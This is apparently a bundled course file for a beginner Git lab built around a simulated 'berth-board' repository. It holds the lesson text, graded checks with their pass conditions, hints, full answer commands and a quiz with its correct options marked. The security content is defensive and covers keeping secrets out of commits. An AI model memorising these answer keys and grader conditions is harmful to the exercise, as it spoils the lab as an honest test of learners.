import"./chunk.JYSITELL.js";var o={id:"26-git",number:26,title:"Git and GitHub",tagline:"Keep every version, work together without overwriting each other, and keep secrets out.",skills:["Commits","History","Undo","Branches","Merge conflicts","Remotes","Pull requests","Rebase","Bisect","Git internals","Signed releases","Workflows","Secret scanning","Repository security"],summary:"Almost every program, script and configuration file in the world lives in Git. You learn it from the first commit to a full investigation, on a simulated computer and on Boatyard, a code hosting site that works like the well-known ones. The security side is in every lab, because attackers read repositories too.",qc:[19,18,18,13,9,9,5],labs:[{schema_version:1,id:"01-first-commits",title:"Your first commits",summary:"Turn a messy folder with files called final2 into a repository that remembers every version, and learn the three places where a change can be.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["git","commit","staging","gitignore"],objectives:["Set up Git with your name","Make a repository and commit to it","Explain the staging area","Keep files out with .gitignore","Write commit messages that help others"],standards:{nist:["SP 800-218"],cwe:["CWE-540"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},apps:["terminal","gitgraph","editor","files","guide"],open:["gitgraph","terminal"],banner:!1,git:{config:!1,show:"/home/learner/berth-board",tab:"areas"},notify:{title:"From: Mary Oakley",body:"The berth board is yours now. It is a folder with files called final2 and OLD. Please put it into Git, so that we can see who changed what, and when.",icon:"report"},files:[{path:"/home/learner/berth-board/berths.csv",age:2,content:`berth,ship,since
1,Albatross,2026-11-14
2,Sandpiper,2026-11-16
3,free,
4,Cormorant,2026-11-17
5,free,
6,Petrel,2026-11-15
`},{path:"/home/learner/berth-board/berths_final2_OLD.csv",age:40,content:`berth,ship,since
1,Albatross,2026-10-02
2,free,
3,Gannet,2026-10-05
`},{path:"/home/learner/berth-board/README.md",age:30,content:`# Berth board

Which ship lies at which berth of Harbourline.

Print the board with \`./show.sh\`.
`},{path:"/home/learner/berth-board/show.sh",age:12,mode:"755",content:`#!/usr/bin/env bash
# Prints the berth board as a table
set -euo pipefail
cd "$(dirname "$0")"
mkdir -p build
column -t -s, berths.csv | tee build/board.txt
echo "$(date '+%F %T') printed" >> debug.log
`},{path:"/home/learner/berth-board/debug.log",age:1,content:`2026-11-16 08:01:12 printed
2026-11-17 08:00:58 printed
`},{path:"/home/learner/berth-board/build/board.txt",age:1,content:`berth  ship       since
1      Albatross  2026-11-14
`}]},checks:[{id:"ver",title:"Which version of Git is on this computer?",type:"answer_submitted",prompt:"Version",accept:["2.43.0","git version 2.43.0"],see:{t:"Set up Git",id:"s-set-up-git"},near:[{k:"cmd",re:"^git -v(ersion)?$",fl:"",html:"Right idea. Use the number that it printed."},{k:"ans",v:"2.43",html:"Almost. Please give all three numbers."}],hints:["Most programs print their version when you ask with two dashes.","Type <code>git --version</code>.","The answer is <strong>2.43.0</strong>."],learnHtml:"Git changes slowly, but it changes. <code>git switch</code> and <code>git restore</code>, for example, are from 2019. With the version you know which manual fits.",answer:{v:"2.43.0"},titleHtml:"Which version of Git is on this computer?"},{id:"who",title:"Tell Git your name and your email address, for all repositories of your account",detail:"Any name you like. For the address, use something like `sam@harbourline.lab`.",type:"simulated_state",condition:"gitconfLike(global, user.name, /\\S/) && gitconfLike(global, user.email, /^\\S+@\\S+\\.\\S+$/)",see:{t:"Set up Git",id:"s-set-up-git"},near:[{k:"if",cond:"gitconfLike(global, user.name, /\\S/) && !gitconfLike(global, user.email, /@/)",html:"The name is set. Now the same for <code>user.email</code>."},{k:"cmd",re:"^git config user\\.",fl:"",html:"Without <code>--global</code>, the setting belongs to one repository, and here is none yet. Add <code>--global</code>."},{k:"cmd",re:"^git config --global (name|email)",fl:"",html:"The settings are called <code>user.name</code> and <code>user.email</code>."}],hints:["The command is <code>git config</code>. It needs the level, the name of the setting and the value.","The settings are called <code>user.name</code> and <code>user.email</code>. A value with a space needs quotes.","<code>git config --global user.name &quot;Sam Field&quot;</code>, then <code>git config --global user.email sam@harbourline.lab</code>."],learnHtml:"Every commit carries a name and an address. Git takes them from your configuration, and it does not check them. <code>--global</code> means: for all repositories of your account.",answer:{cmds:['git config --global user.name "Sam Field"',"git config --global user.email sam@harbourline.lab"]},titleHtml:"Tell Git your name and your email address, for all repositories of your account",detailHtml:"Any name you like. For the address, use something like <code>sam@harbourline.lab</code>."},{id:"init",title:"New repositories should start with a branch called `main`. Set that, then make `~/berth-board` a repository",type:"simulated_state",condition:"gitconfLike(global, init.defaultbranch, /^main$/) && onbranch(/home/learner/berth-board, main)",see:{t:"Make a repository",id:"s-make-a-repository"},near:[{k:"if",cond:"repo(/home/learner) && !repo(/home/learner/berth-board)",html:"You made your whole home folder a repository. Remove that with <code>rm -rf ~/.git</code>, then go to <code>~/berth-board</code> and try again."},{k:"if",cond:"onbranch(/home/learner/berth-board, master)",html:"This repository started with <code>master</code>. Rename the branch: <code>git branch -m main</code>."},{k:"if",cond:"gitconfLike(global, init.defaultbranch, /^main$/) && !repo(/home/learner/berth-board)",html:"The setting is done. Now <code>cd ~/berth-board</code> and <code>git init</code>."}],hints:["First the setting <code>init.defaultBranch</code>, with the value <code>main</code>. Then go to the folder and make it a repository.","<code>git config --global init.defaultBranch main</code>. Then <code>cd ~/berth-board</code>.","Then <code>git init</code>. If you did it before the setting, rename the branch: <code>git branch -m main</code>."],learnHtml:"A repository is a normal folder with a hidden folder <code>.git</code> inside. <code>git init</code> creates it. Your files stay as they are.",answer:{cmds:["git config --global init.defaultBranch main","cd ~/berth-board","git init"]},titleHtml:"New repositories should start with a branch called <code>main</code>. Set that, then make <code>~/berth-board</code> a repository"},{id:"unk",title:"Ask Git for the state of the folder. What does it call files that it does not know yet?",type:"answer_submitted",prompt:"One word",accept:["untracked","untracked files"],see:{t:"The three places",id:"s-the-three-places"},near:[{k:"ans",v:"red",html:"That is the colour. The word is in the heading above the names."},{k:"cmd",re:"^git status",fl:"",html:"Read the heading above the list of files."}],hints:["Type <code>git status</code> inside the folder <code>~/berth-board</code>.","Look at the heading above the red file names.","The heading is Untracked files. The answer is <strong>untracked</strong>."],learnHtml:"<code>git status</code> is the command you will type most. It changes nothing, it only tells you where everything is and what you could do next.",answer:{v:"untracked"},titleHtml:"Ask Git for the state of the folder. What does it call files that it does not know yet?"},{id:"add",title:"Stage `berths.csv`, and only that file",detail:"Watch the window Repo Graph.",type:"simulated_state",condition:"staged(/home/learner/berth-board, berths.csv) && untracked(/home/learner/berth-board, README.md) && untracked(/home/learner/berth-board, debug.log)",see:{t:"The three places",id:"s-the-three-places"},near:[{k:"if",cond:"staged(/home/learner/berth-board, debug.log)",html:"You staged everything, also the log file. Take it all out with <code>git rm -r --cached .</code>, then <code>git add berths.csv</code>."},{k:"cmd",re:"^git add$",fl:"",html:"Git wants to know what to add. Name the file: <code>git add berths.csv</code>."}],hints:["The command is <code>git add</code>, with the name of the file.","Only <code>berths.csv</code>. Not everything with a dot.","<code>git add berths.csv</code>. If you added too much: <code>git rm --cached -r .</code>, and again."],learnHtml:"Staging is choosing. You put a file into the staging area, and only what is there becomes part of the next commit. In the Repo Graph window, the file moves from the left box to the middle one.",answer:{cmds:["git add berths.csv"]},titleHtml:"Stage <code>berths.csv</code>, and only that file",detailHtml:"Watch the window Repo Graph."},{id:"first",title:"Make your first commit, with a message",type:"simulated_state",condition:"commits(/home/learner/berth-board, >=1) && intree(/home/learner/berth-board, HEAD, berths.csv)",see:{t:"Commit",id:"s-commit"},near:[{k:"if",cond:"!staged(/home/learner/berth-board, berths.csv) && !commits(/home/learner/berth-board, >=1)",html:"The staging area is empty. First <code>git add berths.csv</code>."},{k:"cmd",re:`^git commit -m [^"']*$`,fl:"",html:"Put quotes around the message: <code>git commit -m &quot;Add the berth list&quot;</code>."},{k:"prog",name:"git"}],hints:["The command is <code>git commit</code>. The option <code>-m</code> takes the message.","The message needs quotes, because it has spaces.","<code>git commit -m &quot;Add the berth list&quot;</code>"],learnHtml:"A commit saves the content of the staging area for good, with your name, the time and a message. This is the first version of the board.",answer:{cmds:['git commit -m "Add the berth list"']},titleHtml:"Make your first commit, with a message"},{id:"edit",title:"The ship `Kestrel` arrived at berth 3 today. Write that into `berths.csv`, then let Git show you the difference",type:"simulated_state",condition:"has(/home/learner/berth-board/berths.csv, /^3,Kestrel/m) && said(/^git diff/, /\\+3,Kestrel/)",see:{t:"See the difference",id:"s-see-the-difference"},near:[{k:"if",cond:"has(/home/learner/berth-board/berths.csv, /^3,Kestrel/m) && staged(/home/learner/berth-board, berths.csv)",html:"The change is staged already, so <code>git diff</code> is empty. That is the next task. For this one: <code>git restore --staged berths.csv</code>, then <code>git diff</code>."},{k:"if",cond:"has(/home/learner/berth-board/berths.csv, /^3,Kestrel/m)",html:"The file is changed. Now let Git show it: <code>git diff</code>."},{k:"if",cond:"has(/home/learner/berth-board/berths.csv, /^\\d,Kestrel/m)",html:"Kestrel is at the wrong berth. It should be berth 3."}],hints:["Open the file with <code>nano berths.csv</code>, or with the Editor on the desktop. Berth 3 is free.","Change the line <code>3,free,</code> to <code>3,Kestrel,2026-11-18</code> and save. Then run <code>git diff</code>.","Without an editor: <code>sed -i &#39;s/^3,free,/3,Kestrel,2026-11-18/&#39; berths.csv</code>, then <code>git diff</code>."],learnHtml:"<code>git diff</code> shows each changed line twice: the old text with a minus, the new text with a plus. It compares your folder with the staging area.",answer:{cmds:["sed -i 's/^3,free,/3,Kestrel,2026-11-18/' berths.csv","git diff"]},titleHtml:"The ship <code>Kestrel</code> arrived at berth 3 today. Write that into <code>berths.csv</code>, then let Git show you the difference"},{id:"stg",title:"Stage the change. Now a plain `git diff` shows nothing. Show what is staged",type:"simulated_state",condition:"stagedLike(/home/learner/berth-board, berths.csv, /^3,Kestrel/m) && said(/^git (diff .*--(staged|cached)|status .*-v|commit .*-v)/, /\\+3,Kestrel/)",see:{t:"See the difference",id:"s-see-the-difference"},near:[{k:"if",cond:"changed(/home/learner/berth-board, berths.csv)",html:"The change is not staged yet. <code>git add berths.csv</code>."},{k:"if",cond:"stagedLike(/home/learner/berth-board, berths.csv, /^3,Kestrel/m)",html:"It is staged. Now show it with <code>git diff --staged</code>."}],hints:["<code>git add berths.csv</code> first. Then <code>git diff</code> with an option.","The option has the name of the area: <code>--staged</code>. An older name is <code>--cached</code>.","<code>git add berths.csv</code>, then <code>git diff --staged</code>."],learnHtml:"Once a change is staged, <code>git diff</code> is silent, because the folder and the staging area are the same. Professionals look at the staged change before every commit. It is the last moment to see a password or a forgotten test line.",answer:{cmds:["git add berths.csv","git diff --staged"]},titleHtml:"Stage the change. Now a plain <code>git diff</code> shows nothing. Show what is staged"},{id:"msg",title:"Commit it. Write the message like a professional: a capital letter, a verb such as Add or Move, 50 characters or fewer, no full stop",type:"simulated_state",condition:"fileLike(/home/learner/berth-board, HEAD, berths.csv, /^3,Kestrel/m) && anymsgLike(/home/learner/berth-board, HEAD, /^[A-Z][a-z]+ [^\\n]{3,45}[^.\\n]\\n/)",see:{t:"Good messages",id:"s-good-messages"},near:[{k:"if",cond:"msgLike(/home/learner/berth-board, HEAD, /^[a-z]/) && fileLike(/home/learner/berth-board, HEAD, berths.csv, /Kestrel/)",html:"Committed, but the message starts with a small letter. Correct it: <code>git commit --amend -m &quot;Move Kestrel to berth 3&quot;</code>."},{k:"if",cond:"msgLike(/home/learner/berth-board, HEAD, /^[^\\n]*\\.\\n/) && fileLike(/home/learner/berth-board, HEAD, berths.csv, /Kestrel/)",html:"Almost. Leave out the full stop: <code>git commit --amend -m &quot;Move Kestrel to berth 3&quot;</code>."},{k:"if",cond:"msgLike(/home/learner/berth-board, HEAD, /^[^\\n]{51,}/) && fileLike(/home/learner/berth-board, HEAD, berths.csv, /Kestrel/)",html:"Too long. Keep the first line at 50 characters or fewer: <code>git commit --amend -m &quot;Move Kestrel to berth 3&quot;</code>."},{k:"if",cond:"fileLike(/home/learner/berth-board, HEAD, berths.csv, /Kestrel/)",html:"The commit is there. Give it a better message, with a verb and what it does: <code>git commit --amend -m &quot;Move Kestrel to berth 3&quot;</code>."}],hints:["Finish this sentence: &quot;If I apply this commit, it will ...&quot;. The rest is your message.","For example: Move Kestrel to berth 3. No full stop at the end.","<code>git commit -m &quot;Move Kestrel to berth 3&quot;</code>"],learnHtml:"In a year, somebody reads this line in a list with hundreds of others. It should say what the commit does. The common style is an order: Add, Fix, Move, Remove.",answer:{cmds:['git commit -m "Move Kestrel to berth 3"']},titleHtml:"Commit it. Write the message like a professional: a capital letter, a verb such as Add or Move, 50 characters or fewer, no full stop"},{id:"ign",title:"Log files and the folder `build` do not belong in a repository. Write a `.gitignore` and commit it",type:"simulated_state",condition:"ignored(/home/learner/berth-board, debug.log) && ignored(/home/learner/berth-board, other.log) && ignored(/home/learner/berth-board, build/board.txt) && intree(/home/learner/berth-board, HEAD, .gitignore)",see:{t:"Keep files out",id:"s-keep-files-out"},near:[{k:"if",cond:"exists(/home/learner/berth-board/.gitignore) && ignored(/home/learner/berth-board, debug.log) && !ignored(/home/learner/berth-board, other.log)",html:"That ignores one log file only. Use a pattern for all of them: <code>*.log</code>."},{k:"if",cond:"ignored(/home/learner/berth-board, other.log) && ignored(/home/learner/berth-board, build/board.txt)",html:"The rules work, <code>git status</code> proves it. Now add and commit the file <code>.gitignore</code> itself."},{k:"if",cond:"exists(/home/learner/berth-board/gitignore)",html:"The name begins with a dot: <code>.gitignore</code>. Rename it: <code>mv gitignore .gitignore</code>."},{k:"if",cond:"tracked(/home/learner/berth-board, debug.log)",html:"<code>debug.log</code> is already tracked, so the rule has no effect on it. Stop that with <code>git rm --cached debug.log</code>, and commit."}],hints:["You need two lines: one for all files that end in <code>.log</code>, one for the folder <code>build</code>.","The lines are <code>*.log</code> and <code>build/</code>. Write them with nano, or with <code>printf</code>.","<code>printf &#39;*.log\\nbuild/\\n&#39; &gt; .gitignore</code>, then <code>git add .gitignore</code>, then <code>git commit -m &quot;Ignore logs and build results&quot;</code>."],learnHtml:"Logs and build results change all the time and can be made again. In a repository they only make noise, and logs often contain things that nobody should see. <code>.gitignore</code> lists patterns, one per line.",answer:{cmds:["printf '*.log\\nbuild/\\n' > .gitignore","git add .gitignore",'git commit -m "Ignore logs and build results"']},titleHtml:"Log files and the folder <code>build</code> do not belong in a repository. Write a <code>.gitignore</code> and commit it"},{id:"rest",title:"Stage and commit everything else, until Git says that the working tree is clean",type:"simulated_state",condition:"nothingnew(/home/learner/berth-board) && intree(/home/learner/berth-board, HEAD, show.sh) && intree(/home/learner/berth-board, HEAD, README.md) && nointree(/home/learner/berth-board, HEAD, debug.log)",see:{t:"The three places",id:"s-the-three-places"},near:[{k:"if",cond:"intree(/home/learner/berth-board, HEAD, debug.log)",html:"The log file is in the repository. Take it out with <code>git rm --cached debug.log</code>, and commit."},{k:"if",cond:"staged(/home/learner/berth-board, show.sh)",html:"Staged. One step is missing: <code>git commit -m &quot;Add the script and the readme&quot;</code>."}],hints:["Stage everything with one command, then look at <code>git status</code>.","<code>git add .</code>, then commit with a message.","<code>git add .</code>, then <code>git commit -m &quot;Add the script and the readme&quot;</code>. <code>git status</code> should say: working tree clean."],learnHtml:"Now that <code>.gitignore</code> keeps the noise away, <code>git add .</code> is safe. The dot means this folder and everything in it. Look at <code>git status</code> before you commit.",answer:{cmds:["git add .",'git commit -m "Add the script and the readme"']},titleHtml:"Stage and commit everything else, until Git says that the working tree is clean"},{id:"old",title:"Delete `berths_final2_OLD.csv` with Git. In the commit, explain why, in a second paragraph below the first line",type:"simulated_state",condition:"nointree(/home/learner/berth-board, HEAD, berths_final2_OLD.csv) && gone(/home/learner/berth-board/berths_final2_OLD.csv) && intree(/home/learner/berth-board, HEAD, show.sh) && anymsgLike(/home/learner/berth-board, HEAD, /^[^\\n]+\\n\\n\\S/)",see:{t:"Delete and rename",id:"s-delete-and-rename"},near:[{k:"if",cond:"gone(/home/learner/berth-board/berths_final2_OLD.csv) && nointree(/home/learner/berth-board, HEAD, berths_final2_OLD.csv) && !msgLike(/home/learner/berth-board, HEAD, /^[^\\n]+\\n\\n\\S/)",html:"Deleted and committed, but without a reason. Add it: <code>git commit --amend -m &quot;Remove the old berth list&quot; -m &quot;Git keeps old versions now.&quot;</code>"},{k:"if",cond:"gone(/home/learner/berth-board/berths_final2_OLD.csv) && changed(/home/learner/berth-board, berths_final2_OLD.csv)",html:"You deleted it without Git. That is fine, stage it now: <code>git add -A</code>."},{k:"if",cond:"gone(/home/learner/berth-board/berths_final2_OLD.csv)",html:"Now commit it, with two times <code>-m</code>: one for the first line, one for the reason."}],hints:["<code>git rm</code> deletes the file and stages that in one step.","For a second paragraph, use <code>-m</code> twice, or run <code>git commit</code> and write in the editor.","<code>git rm berths_final2_OLD.csv</code>, then <code>git commit -m &quot;Remove the old berth list&quot; -m &quot;Git keeps old versions now.&quot;</code>"],learnHtml:"Copies called final2 and OLD are what people do without version control. You can delete them now, because Git remembers. The reason belongs into the message, below an empty line.",answer:{cmds:["git rm berths_final2_OLD.csv",'git commit -m "Remove the old berth list" -m "Git keeps old versions now, so nobody needs this copy."']},titleHtml:"Delete <code>berths_final2_OLD.csv</code> with Git. In the commit, explain why, in a second paragraph below the first line"},{id:"back",title:"The old file is gone from the folder, but not from the history. Print it from the commit before",detail:"`git show`, with the name of a commit, a colon and the file.",type:"simulated_state",condition:"said(/^git (show|cat-file)/, /3,Gannet/)",see:{t:"Delete and rename",id:"s-delete-and-rename"},near:[{k:"cmd",re:"^git show HEAD:",fl:"",html:"In HEAD, the file is deleted already. Go one commit back: <code>HEAD~1</code>."},{k:"cmd",re:"^cat ",fl:"",html:"<code>cat</code> reads only your folder, and there it is gone. Ask Git: <code>git show HEAD~1:berths_final2_OLD.csv</code>."},{k:"cmd",re:"^git show HEAD~\\d+ ",fl:"",html:"The commit and the file are joined with a colon, without a space."}],hints:["<code>HEAD~1</code> is the commit before the newest one. In that version, the file still existed.","The form is <code>git show commit:file</code>, without spaces around the colon.","<code>git show HEAD~1:berths_final2_OLD.csv</code>"],learnHtml:"Nothing that was committed is really gone. That is comfort when you delete the wrong file. It is also the reason why a password that was committed once has to be changed, not only deleted.",answer:{cmds:["git show HEAD~1:berths_final2_OLD.csv"]},titleHtml:"The old file is gone from the folder, but not from the history. Print it from the commit before",detailHtml:"<code>git show</code>, with the name of a commit, a colon and the file."}],flags:[],quiz:[{id:"q1",prompt:"You changed a file, ran `git add`, and then changed it again. What does `git commit` save?",options:["Nothing until you add the file again","The newest text of the file, as it is on the disk now","The text as it was when you ran `git add`","Both versions, one after the other"],correct:2,explanation:"`git add` takes a copy into the staging area. A later change is not in it. `git status` shows the file twice then: once as staged, once as not staged.",promptHtml:"You changed a file, ran <code>git add</code>, and then changed it again. What does <code>git commit</code> save?",optionsHtml:["Nothing until you add the file again","The newest text of the file, as it is on the disk now","The text as it was when you ran <code>git add</code>","Both versions, one after the other"],explHtml:"<code>git add</code> takes a copy into the staging area. A later change is not in it. <code>git status</code> shows the file twice then: once as staged, once as not staged."},{id:"q2",prompt:"Is your email address in a commit private?",options:["No, but Git stores only a hash of it, not the text","No, everybody who has the repository can read it","Yes, unless you push to a public site","Yes, only you and your team can see it"],correct:1,explanation:"Every copy of the repository contains name and address of every author. Hosting sites offer an address that hides yours. Attackers collect these addresses for phishing.",promptHtml:"Is your email address in a commit private?",optionsHtml:["No, but Git stores only a hash of it, not the text","No, everybody who has the repository can read it","Yes, unless you push to a public site","Yes, only you and your team can see it"],explHtml:"Every copy of the repository contains name and address of every author. Hosting sites offer an address that hides yours. Attackers collect these addresses for phishing."},{id:"q3",prompt:"Which message helps a colleague most, a year from now?",options:["Fix berth 7 showing twice after midnight","changes from Tuesday","Update of several files, see my email of Tuesday","asdf"],correct:0,explanation:"It says what the commit does. The change itself shows how. If the reason is not obvious, it belongs in the paragraph below.",promptHtml:"Which message helps a colleague most, a year from now?",optionsHtml:["Fix berth 7 showing twice after midnight","changes from Tuesday","Update of several files, see my email of Tuesday","asdf"],explHtml:"It says what the commit does. The change itself shows how. If the reason is not obvious, it belongs in the paragraph below."},{id:"q4",prompt:"`passwords.txt` is already committed. You add it to `.gitignore`. What happens?",options:["Nothing. Git goes on tracking it","Git encrypts it before the next push","It disappears from the whole history","Git deletes the file from your folder"],correct:0,explanation:"`.gitignore` works only for files that Git does not know yet. `git rm --cached` stops the tracking, but older commits still contain the file. Lab 13 shows how to clean that up.",promptHtml:"<code>passwords.txt</code> is already committed. You add it to <code>.gitignore</code>. What happens?",optionsHtml:["Nothing. Git goes on tracking it","Git encrypts it before the next push","It disappears from the whole history","Git deletes the file from your folder"],explHtml:"<code>.gitignore</code> works only for files that Git does not know yet. <code>git rm --cached</code> stops the tracking, but older commits still contain the file. Lab 13 shows how to clean that up."},{id:"q5",prompt:"Where is the whole history of a repository stored?",options:["In the last commit only","In your home folder","On a server of the Git project","In the folder `.git`, inside your project"],correct:3,explanation:"Copy the folder and you have the full history. Delete `.git` and only the current files are left. That is also why a web server must never hand out this folder.",promptHtml:"Where is the whole history of a repository stored?",optionsHtml:["In the last commit only","In your home folder","On a server of the Git project","In the folder <code>.git</code>, inside your project"],explHtml:"Copy the folder and you have the full history. Delete <code>.git</code> and only the current files are left. That is also why a web server must never hand out this folder."}],groups:[{title:"Set up",checks:["ver","who","init"]},{title:"The three places",checks:["unk","add","first"]},{title:"Change, look, commit",checks:["edit","stg","msg"]},{title:"Keep it clean",checks:["ign","rest","old","back"]}],walk:`<ol>
<li>Print the version.</li>
<li>Set your name and address with <code>git config --global</code>.</li>
<li>Set <code>init.defaultBranch</code>, go to <code>~/berth-board</code> and run <code>git init</code>.</li>
<li>Read <code>git status</code>.</li>
<li>Stage one file.</li>
<li>Commit it.</li>
<li>Change a line and look at <code>git diff</code>.</li>
<li>Stage it and look at <code>git diff --staged</code>.</li>
<li>Commit with a good message.</li>
<li>Write <code>.gitignore</code> and commit it.</li>
<li>Commit the rest.</li>
<li>Remove the old file, with a reason.</li>
<li>Print it from the history.</li>
</ol>
`,lessonHtml:`<p>Git is a <strong>version control system</strong>: it keeps every version of your files, together with who changed them, when and why. It was written in 2005 for the Linux kernel. Today nearly every program, script and server configuration lives in it. For security people it is a daily tool twice over: you use it for your own scripts, and you investigate what others left in it.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Set up Git with your name and email address</li>
<li>Make a repository and save versions, called commits</li>
<li>The three places where a change can be: folder, staging area, repository</li>
<li>Keep files out with <code>.gitignore</code></li>
<li>Write messages that still help in a year</li>
</ul>
<h2 id="s-set-up-git">Set up Git</h2>
<p>Git writes your name and email address into every commit. You set them once.</p>
<pre><code class="language-bash">git --version
git config --global user.name &quot;Sam Field&quot;
git config --global user.email sam@harbourline.lab
git config --global init.defaultBranch main
git config --list --show-origin
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Level</th>
<th>File</th>
<th>Counts for</th>
</tr>
</thead>
<tbody><tr>
<td><code>--system</code></td>
<td><code>/etc/gitconfig</code></td>
<td>everybody on this computer</td>
</tr>
<tr>
<td><code>--global</code></td>
<td><code>~/.gitconfig</code></td>
<td>you, in all repositories</td>
</tr>
<tr>
<td><code>--local</code> (standard)</td>
<td><code>.git/config</code></td>
<td>this repository only</td>
</tr>
</tbody></table></div>
<p>The more special level wins: local over global, global over system.</p>
<p>Two things to know:</p>
<ul>
<li><strong>The name is not checked.</strong> Git believes whatever you type. Anybody can make a commit that carries your name. Lab 11 shows signatures, the answer to that.</li>
<li><strong>The address is not private.</strong> Everybody with a copy of the repository can read it.</li>
</ul>
<p><code>init.defaultBranch</code> is the name of the first branch. Git itself still starts with <code>master</code> unless you set this (Git 3.0 is planned to change that). Most hosting sites use <code>main</code>. A <strong>branch</strong> is a line of work. Until lab 4, one is enough.</p>
<h2 id="s-make-a-repository">Make a repository</h2>
<p>A <strong>repository</strong> (short: repo) is a folder with a history. <code>git init</code> makes one out of the folder you are in:</p>
<pre><code class="language-bash">cd ~/berth-board
git init
</code></pre>
<p>This creates one hidden folder, <code>.git</code>. It holds the complete history. Your own files are not touched. If you delete <code>.git</code>, the history is gone and your files stay.</p>
<h2 id="s-the-three-places">The three places</h2>
<p>A change goes through three places. This is the most important idea of Git:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Place</th>
<th>What it is</th>
<th>How a change gets there</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Working folder</strong> (working tree)</td>
<td>the files that you see and edit</td>
<td>your editor</td>
</tr>
<tr>
<td><strong>Staging area</strong> (index)</td>
<td>the content of the next commit</td>
<td><code>git add file</code></td>
</tr>
<tr>
<td><strong>Repository</strong></td>
<td>all commits so far</td>
<td><code>git commit</code></td>
</tr>
</tbody></table></div>
<p>Why the extra step? Because you often change several things at once. With the staging area, you choose which of them belong together in one commit.</p>
<p><code>git status</code> tells you where everything is. Run it before and after each command until you know what it will say. In front of the file names you find words like these:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Word</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td>Untracked</td>
<td>Git does not know this file yet</td>
</tr>
<tr>
<td>Changes not staged</td>
<td>changed, but not in the staging area</td>
</tr>
<tr>
<td>Changes to be committed</td>
<td>staged, part of the next commit</td>
</tr>
<tr>
<td>nothing to commit, working tree clean</td>
<td>all three places are the same</td>
</tr>
</tbody></table></div>
<p>The short form <code>git status -s</code> uses two columns: the left one is the staging area, the right one is the folder. <code>??</code> is untracked, <code>A </code> added, <code>M </code> modified and staged, <code> M</code> modified and not staged.</p>
<h2 id="s-commit">Commit</h2>
<p>A <strong>commit</strong> is a saved version of the whole project, with author, date, message and a link to the commit before it.</p>
<pre><code class="language-bash">git add berths.csv          # one file
git add .                   # everything in this folder
git commit -m &quot;Add the berth list&quot;
</code></pre>
<p>Git answers with something like this:</p>
<pre><code>[main (root-commit) 4f1c2ab] Add the berth list
 1 file changed, 7 insertions(+)
 create mode 100644 berths.csv
</code></pre>
<p><code>4f1c2ab</code> is the start of the commit&#39;s name: a <strong>hash</strong>, calculated from its content. Nobody can change a commit without changing its name.</p>
<p>If you leave out <code>-m</code>, an editor opens for the message. Here that is nano: write, then <strong>Ctrl+O</strong>, Enter, <strong>Ctrl+X</strong>. Lines that start with <code>#</code> are ignored. An empty message stops the commit. On other computers the editor is often vim: press <code>i</code> to write, then Esc and <code>:wq</code>.</p>
<p>Mistyped the message? <code>git commit --amend</code> replaces the newest commit. Do that only before you share it.</p>
<h2 id="s-see-the-difference">See the difference</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Compares</th>
</tr>
</thead>
<tbody><tr>
<td><code>git diff</code></td>
<td>the folder with the staging area: what is <strong>not</strong> staged yet</td>
</tr>
<tr>
<td><code>git diff --staged</code></td>
<td>the staging area with the last commit: what you are about to commit</td>
</tr>
<tr>
<td><code>git diff HEAD</code></td>
<td>the folder with the last commit: both together</td>
</tr>
</tbody></table></div>
<p><strong>HEAD</strong> is Git&#39;s name for the commit where you are now. A diff looks like this:</p>
<pre><code class="language-diff">@@ -1,7 +1,7 @@
 2,Sandpiper,2026-11-16
-3,free,
+3,Kestrel,2026-11-18
 4,Cormorant,2026-11-17
</code></pre>
<p>Lines with <code>-</code> are the old text, lines with <code>+</code> the new one. A changed line appears as one of each. Look at <code>git diff --staged</code> before <strong>every</strong> commit. Most leaked passwords could have been seen there.</p>
<h2 id="s-good-messages">Good messages</h2>
<p>The first line is the <strong>subject</strong>. The usual rules:</p>
<ol>
<li>50 characters or fewer, starts with a capital letter, no full stop at the end.</li>
<li>Begin with a verb, as if you gave an order: Add, Fix, Remove, Move.</li>
<li>If the reason is not obvious, leave one empty line and explain <strong>why</strong> below it.</li>
</ol>
<pre><code>Remove the old berth list from October

It was a manual backup. Git keeps the old versions now,
so nobody needs files called final2 any more.
</code></pre>
<p>On the command line, a second <code>-m</code> makes the second paragraph: <code>git commit -m &quot;Subject&quot; -m &quot;The reason.&quot;</code></p>
<p>Keep commits small. One commit, one idea: then it can be understood, checked and undone alone.</p>
<h2 id="s-keep-files-out">Keep files out</h2>
<p>Some files must not be in a repository: results that can be made again, log files, large data, and above all <strong>secrets</strong>. List them in a file called <code>.gitignore</code>:</p>
<pre><code># everything that ends in .log
*.log
# a whole folder
build/
# settings with passwords
.env
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Pattern</th>
<th>Ignores</th>
</tr>
</thead>
<tbody><tr>
<td><code>*.log</code></td>
<td>files ending in .log, in every folder</td>
</tr>
<tr>
<td><code>build/</code></td>
<td>folders called build, with everything in them</td>
</tr>
<tr>
<td><code>/todo.txt</code></td>
<td>only the one at the top</td>
</tr>
<tr>
<td><code>docs/**/*.pdf</code></td>
<td>PDF files anywhere below docs</td>
</tr>
<tr>
<td><code>!keep.log</code></td>
<td>an exception: do not ignore this one</td>
</tr>
</tbody></table></div>
<p>Commit the <code>.gitignore</code>, so that it works for everybody. It has no effect on files that Git already tracks. <code>git check-ignore -v file</code> tells you which rule matches.</p>
<h2 id="s-delete-and-rename">Delete and rename</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>git rm file</code></td>
<td>deletes the file and stages that</td>
</tr>
<tr>
<td><code>git rm --cached file</code></td>
<td>only stops tracking it, the file stays on your disk</td>
</tr>
<tr>
<td><code>git mv old new</code></td>
<td>renames the file and stages that</td>
</tr>
</tbody></table></div>
<p>A deleted file is still in the older commits. <code>git show HEAD~1:file</code> prints it as it was one commit before. <code>HEAD~1</code> means one commit before HEAD, <code>HEAD~2</code> two, and so on. This is comfort for you, and a danger when the file was a password list.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
